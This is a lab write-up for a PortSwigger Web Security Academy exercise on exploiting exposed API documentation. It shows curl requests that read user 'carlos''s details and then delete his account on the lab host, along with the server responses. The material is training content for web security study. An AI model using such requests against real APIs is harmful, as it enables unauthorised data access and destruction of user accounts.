---
title: "Operating an Endpoint Using Documentation | PortSwigger"
description: >-
  Operating an Endpoint Exploiting an Endpoint Using Documentation notes for
  PortSwigger Web Security Academy labs, including exploitation workflow,
  payload testing, Burp Suite validation, and remediati
icon: plug
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Operating an Endpoint Using Documentation

### Exploiting an API Endpoint Using Documentation

**Lab objective**

The objective of this lab is to locate exposed API documentation and then to use an endpoint to remove the user **carlos**. / A valid account is provided for testing:

* **Credentials**: `wiener:peter`

**Discovery of API documentation**

Exploring the application identifies a route leading to a **REST API** containing its documentation. / This documentation clearly describes the available endpoints and even provides examples of ready-to-use requests, including in the form of **curl** commands.

<figure><img src="../../.gitbook/assets/{F84034CF-B750-45B1-B1A0-18404C268350}.png" alt=""><figcaption></figcaption></figure>

**Recovery of user information**

From the documentation, it is observed that an endpoint allows a user to retrieve information by specifying his name. / The request provided provides user data **carlos**:

* Request:
* Method: `GET`
* Endpoint: `/api/user/carlos`

{% code overflow="wrap" %}
```bash
curl -vgw "/n" -X GET 'https://0a73004e0348a82c81d3ca78004c00f7.web-security-academy.net/api/user/carlos'
```
{% endcode %}

* Answer:
* The server returns a JSON object containing the user name and email address.

```json
{
  "username": "carlos",
  "email": "carlos@carlos-montoya.net"
}
```

<figure><img src="../../.gitbook/assets/{1AE03A8E-62A8-443F-9A51-3464E49D9F5F}.png" alt=""><figcaption></figcaption></figure>

**Deletion of the carlos user**

Documentation also indicates that it is possible to delete a user via a dedicated request. / Using the corresponding endpoint with the appropriate method:

* Request:
* Method: `DELETE`
* Endpoint: `/api/user/carlos`

{% code overflow="wrap" %}
```bash
curl -vgw "/n" -X DELETE 'https://0a73004e0348a82c81d3ca78004c00f7.web-security-academy.net/api/user/carlos' -d '{}'
```
{% endcode %}

* Result:
* The server accepts the request and returns a message confirming the removal of the user.

```json
{
  "status": "User deleted"
}
```

<figure><img src="../../.gitbook/assets/{C1A96813-127E-4F44-A97C-F592F1E7B7CD}.png" alt=""><figcaption></figcaption></figure>
